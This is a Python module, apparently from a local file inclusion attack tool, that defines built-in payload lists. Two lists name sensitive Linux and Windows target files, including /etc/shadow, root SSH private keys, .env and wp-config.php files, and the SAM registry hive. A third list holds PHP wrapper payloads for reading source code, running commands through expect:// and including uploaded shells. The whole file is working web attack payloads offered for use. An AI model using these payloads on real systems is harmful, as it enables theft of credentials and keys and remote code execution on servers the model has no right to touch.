from __future__ import annotations

from typing import List

# ─── BUILT-IN PAYLOADS ────────────────────────────────────────
LINUX_PATHS: List[str] = [
    "/etc/passwd", "/etc/shadow", "/etc/hosts", "/etc/hostname",
    "/etc/os-release", "/etc/issue", "/etc/crontab", "/etc/fstab",
    "/etc/group", "/etc/resolv.conf", "/etc/sudoers",
    "/etc/ssh/sshd_config", "/etc/ssh/ssh_config",
    "/etc/apache2/apache2.conf", "/etc/nginx/nginx.conf",
    "/etc/nginx/sites-enabled/default",
    "/etc/mysql/my.cnf", "/etc/mysql/mysql.conf.d/mysqld.cnf",
    "/etc/php/8.2/fpm/php.ini", "/etc/php/8.1/cli/php.ini",
    "/etc/php/7.4/apache2/php.ini",
    "/proc/self/environ", "/proc/self/cmdline", "/proc/self/status",
    "/proc/version", "/proc/net/tcp", "/proc/net/tcp6",
    "/proc/self/fd/0", "/proc/self/fd/1",
    "/var/log/apache2/access.log", "/var/log/apache2/error.log",
    "/var/log/nginx/access.log", "/var/log/nginx/error.log",
    "/var/log/auth.log", "/var/log/syslog",
    "/var/log/mail.log", "/var/log/dpkg.log",
    "/var/www/html/index.php", "/var/www/html/config.php",
    "/var/www/html/.env", "/var/www/html/wp-config.php",
    "/home/www-data/.bash_history", "/home/www-data/.bashrc",
    "/root/.bash_history", "/root/.bashrc", "/root/.profile",
    "/root/.ssh/id_rsa", "/root/.ssh/id_ed25519",
    "/root/.ssh/authorized_keys", "/root/.ssh/known_hosts",
    "/usr/local/etc/php.ini",
    "/usr/share/nginx/html/index.html",
]

WINDOWS_PATHS: List[str] = [
    "C:/Windows/win.ini", "C:/boot.ini",
    "C:/Windows/System32/drivers/etc/hosts",
    "C:/Windows/System32/config/SAM",
    "C:/Windows/System32/config/SYSTEM",
    "C:/inetpub/wwwroot/web.config",
    "C:/inetpub/wwwroot/index.asp",
    "C:/xampp/apache/conf/httpd.conf",
    "C:/xampp/php/php.ini",
    "C:/xampp/mysql/bin/my.ini",
    "C:/Windows/system.ini", "C:/Windows/PHP.ini",
    "C:/Windows/repair/SAM", "C:/Windows/repair/SYSTEM",
    "C:/Program Files/Apache Group/Apache/conf/httpd.conf",
    "C:/Program Files (x86)/EasyPHP/mysql/my.ini",
    "C:/wamp/apache2/conf/httpd.conf",
    "C:/wamp/php/php.ini",
    "C:/AppServ/Apache/conf/httpd.conf",
]

PHP_WRAPPERS: List[str] = [
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=config.php",
    "php://filter/convert.base64-encode/resource=../config.php",
    "php://filter/convert.base64-encode/resource=../../config.php",
    "php://filter/read=convert.base64-encode/resource=../config.php",
    "php://filter/zlib.deflate/convert.base64-encode/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
    "data://text/plain,<?php phpinfo();?>",
    "expect://id",
    "expect://whoami",
    "zip://shell.zip%23shell.php",
    "phar://./phar.phar/shell.php",
]

